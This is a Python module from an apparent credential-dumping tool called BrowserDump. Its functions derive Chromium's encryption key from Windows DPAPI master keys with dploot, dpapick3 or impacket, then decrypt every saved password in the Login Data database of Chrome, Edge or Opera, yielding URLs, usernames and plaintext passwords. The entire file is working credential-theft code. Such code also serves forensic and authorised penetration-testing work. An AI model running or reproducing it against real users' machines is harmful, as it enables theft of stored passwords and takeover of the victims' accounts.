#!/usr/bin/env python3
"""
BrowserDump — Shared Chromium browser utility functions.

Common decryption, database processing, and key derivation logic
used by Chrome, Edge, and Opera extraction scripts.
"""
from __future__ import annotations

import sqlite3
import sys
import tempfile
from pathlib import Path

from Cryptodome.Cipher import AES

from lib.dpapi import (
    MK_LINE_RE, HAS_DPAPICK3, DPAPI_BLOB_MAGIC,
    BrowserDumpError, MasterKeyError, DPAPIError, ProfileError,
    mk_lines_to_dict, dpapi_decrypt, extract_dpapi_blob, get_app_bound_blob,
    blob_guid_to_str, masterkey_guid_from_blob, parse_masterkeys_file,
    run_dploot_blob, get_key_from_dploot_blob, get_key_from_impacket,
)


def decrypt_aes_gcm(
    key: bytes, encrypted_value: bytes, verbose: bool = False, label: str = ""
) -> str:
    """Decrypt AES-256-GCM encrypted value: prefix(3) + nonce(12) + ciphertext + tag(16)."""
    if not encrypted_value or len(encrypted_value) < 3 + 12 + 16:
        if verbose:
            sys.stderr.write("[skip] %spassword_value too short (len=%d)\n" % (label, len(encrypted_value)))
        return ""
    nonce = encrypted_value[3:15]
    ciphertext = encrypted_value[15:-16]
    tag = encrypted_value[-16:]
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    try:
        return cipher.decrypt_and_verify(ciphertext, tag).decode("utf-8", errors="replace")
    except Exception as e:
        if verbose:
            sys.stderr.write("[skip] %sdecrypt error: %s\n" % (label, e))
        return ""


def decrypt_chromium_login(
    aeskey: bytes,
    encrypted_value: bytes,
    v20_key: bytes | None = None,
    verbose: bool = False,
) -> str:
    """Decrypt a single Chromium password blob, dispatching by version prefix (v10/v11/v20)."""
    if not encrypted_value or len(encrypted_value) < 3 + 12 + 16:
        return ""
    prefix = encrypted_value[:3]
    if prefix in (b"v10", b"v11"):
        return decrypt_aes_gcm(aeskey, encrypted_value, verbose, "v10: ")
    if prefix == b"v20":
        if not v20_key:
            if verbose:
                sys.stderr.write("[skip] v20: no key available (need --system-mk)\n")
            return ""
        return decrypt_aes_gcm(v20_key, encrypted_value, verbose, "v20: ")
    if verbose:
        sys.stderr.write(
            "[skip] prefix %r -- unknown format\n"
            % (prefix.decode("latin-1", errors="replace"),)
        )
    return ""


def resolve_profile_root(blobs: Path, user: str | None) -> Path:
    """Resolve the user profile root directory within the blobs tree."""
    root = blobs / user if user else blobs
    if not root.is_dir():
        raise ProfileError("Directory not found: %s" % root)
    return root


def get_aes_key_dploot_mkfile(
    local_state_path: str, mk_lines: list[str], verbose: bool
) -> bytes:
    """Decrypt the Local State DPAPI blob using dploot with a masterkeys file."""
    blob = extract_dpapi_blob(local_state_path)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as tf:
        tf.write(blob)
        tmp_blob = tf.name
    with tempfile.NamedTemporaryFile(mode="w", suffix=".mk", delete=False, encoding="utf-8") as mf:
        for ln in mk_lines:
            mf.write(ln + "\n")
        mk_path = mf.name
    try:
        if verbose:
            print("[*] dploot blob: Local State DPAPI blob + masterkeys file (%d lines)" % len(mk_lines))
        return get_key_from_dploot_blob(tmp_blob, mkfile_path=mk_path)
    finally:
        Path(tmp_blob).unlink(missing_ok=True)
        Path(mk_path).unlink(missing_ok=True)


def masterkey_guid_from_local_state_blob(local_state_path: str) -> str:
    """Extract the DPAPI master key GUID referenced by the Local State blob."""
    blob = extract_dpapi_blob(local_state_path)
    return masterkey_guid_from_blob(blob)


def try_aes_key_impacket_fallback(
    local_state_path: str, mk_lines: list[str], guid_needle: str, verbose: bool
) -> bytes | None:
    """Attempt to decrypt the Local State blob via impacket-dpapi as a fallback."""
    g = guid_needle.lower()
    for ln in mk_lines:
        m = MK_LINE_RE.match(ln)
        if not m or m.group(1).lower() != g:
            continue
        hx = m.group(2)
        if len(hx) < 64:
            if verbose:
                print(
                    "[!] GUID %s has hex length %d -- probably not a full master key "
                    "(need dploot masterkeys output with full hex)."
                    % (g, len(hx)),
                    file=sys.stderr,
                )
            return None
        if verbose:
            print("[*] Fallback: impacket-dpapi unprotect for GUID %s" % g)
        return get_key_from_impacket(local_state_path, hx)
    return None


def process_chromium_login_db(
    login_data_path: str,
    aeskey: bytes,
    verbose: bool,
    v20_key: bytes | None = None,
    browser: str = "chrome",
) -> tuple[list[tuple[str, str, str, str]], int]:
    """Read a Chromium Login Data database and decrypt all stored credentials.

    Returns a list of (url, username, password, version) tuples and a count of v20 entries.
    """
    conn = sqlite3.connect(login_data_path)
    conn.row_factory = sqlite3.Row
    cur = conn.execute(
        "SELECT origin_url, action_url, username_value, password_value, signon_realm "
        "FROM logins WHERE password_value IS NOT NULL AND password_value != ''"
    )
    rows = cur.fetchall()
    conn.close()

    logins: list[tuple[str, str, str, str]] = []
    v20_count = 0
    for r in rows:
        url = r["origin_url"] or r["action_url"] or r["signon_realm"] or ""
        username = (r["username_value"] or "").strip()
        pwd_blob = r["password_value"]
        if pwd_blob is None:
            continue
        if isinstance(pwd_blob, str):
            pwd_blob = pwd_blob.encode("latin-1")
        if len(pwd_blob) >= 3 and pwd_blob[:3] == b"v20":
            v20_count += 1
        pwd = decrypt_chromium_login(aeskey, pwd_blob, v20_key=v20_key, verbose=verbose)
        version = pwd_blob[:3].decode("latin-1") if len(pwd_blob) >= 3 else "?"
        logins.append((url, username, pwd or "", version))
    return logins, v20_count


def resolve_aes_key_from_blobs(
    root: Path, mk_path: Path, verbose: bool, browser_subdir: str = "chrome"
) -> tuple[bytes, Path]:
    """Locate Local State and Login Data in a browser subdir, then derive the AES key.

    Tries multiple decryption strategies in order:
      1. dploot blob CLI
      2. dpapick3 direct DPAPI decrypt
      3. impacket-dpapi fallback
    """
    browser_dir = root / browser_subdir
    local_state = browser_dir / "Local State"
    login_data = browser_dir / "Login Data"
    if not local_state.exists():
        raise ProfileError(
            "Not found: %s (expected %s/ directory with Local State)" % (local_state, browser_subdir)
        )
    if not login_data.exists():
        raise ProfileError("Not found: %s" % login_data)
    if not mk_path.exists():
        raise ProfileError("Master keys file not found: %s" % mk_path)

    mk_lines = parse_masterkeys_file(mk_path)
    if verbose:
        try:
            print("[*] MasterKey GUID in Local State blob: %s"
                  % masterkey_guid_from_local_state_blob(str(local_state)))
        except Exception as e:
            print("[!] GUID from Local State: %s" % e, file=sys.stderr)

    aeskey = None

    try:
        aeskey = get_aes_key_dploot_mkfile(str(local_state), mk_lines, verbose)
        if verbose:
            print("[OK] os_crypt AES key via dploot blob")
    except (BrowserDumpError, SystemExit) as e:
        if verbose:
            print("[!] dploot blob: %s" % e, file=sys.stderr)

    if aeskey is None and HAS_DPAPICK3:
        mk_dict = mk_lines_to_dict(mk_lines)
        blob = extract_dpapi_blob(str(local_state))
        dec = dpapi_decrypt(blob, mk_dict)
        if dec and len(dec) >= 32:
            aeskey = dec[:32]
            if verbose:
                print("[OK] os_crypt AES key via dpapick3")

    if aeskey is None:
        try:
            guid_str = masterkey_guid_from_local_state_blob(str(local_state))
            aeskey = try_aes_key_impacket_fallback(str(local_state), mk_lines, guid_str, verbose)
            if aeskey is not None and verbose:
                print("[OK] os_crypt AES key via impacket-dpapi")
        except Exception:
            pass

    if aeskey is None:
        raise DPAPIError(
            "Failed to decrypt DPAPI blob from Local State. "
            "Verify the master keys belong to the same Windows user and contain full hex."
        )
    return aeskey, login_data
